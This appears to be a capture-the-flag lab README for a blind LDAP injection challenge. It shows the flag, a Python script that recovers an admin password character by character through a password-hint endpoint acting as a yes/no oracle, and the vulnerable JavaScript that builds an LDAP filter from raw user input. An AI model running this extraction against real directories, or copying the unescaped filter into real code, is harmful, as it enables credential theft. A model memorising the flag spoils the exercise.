# LDAP Injection — Hard

**Category:** 06-injection
**Flag:** `FLAG{ldap_injection_hard_ok}`

## Objective

Login now blocks `*`, `(`, and `)` — both earlier tricks are genuinely
closed there. A "forgot your password, get a hint" feature builds its
own filter the same unsafe way, with no filtering whatsoever.

## Run

```bash
./run.sh   # port 14603
```

## Extraction Script

```python
import json, urllib.request, string

url = "http://localhost:14603/api/password-hint"
charset = "0123456789abcdef"   # the password is hex
found = ""
for pos in range(24):
    for c in charset:
        body = json.dumps({"prefix": found + c + "*"}).encode()
        req = urllib.request.Request(url, data=body, headers={"Content-Type": "application/json"}, method="POST")
        r = json.loads(urllib.request.urlopen(req).read().decode())
        if r["matches"]:
            found += c
            break
    else:
        break
print("password:", found)
```

## The Bug

```js
const filterStr = `(&(uid=admin)(userPassword=${prefix}))`;   // 🚨 no filtering at all
res.json({ matches: matches.length > 0 });   // boolean oracle
```

`prefix = "<guess>*"` asks "does admin's password start with this?" —
a classic blind LDAP injection oracle. Login being airtight doesn't
help when a second endpoint, built the same unsafe way for a
convenience feature, leaks the same secret one character at a time.
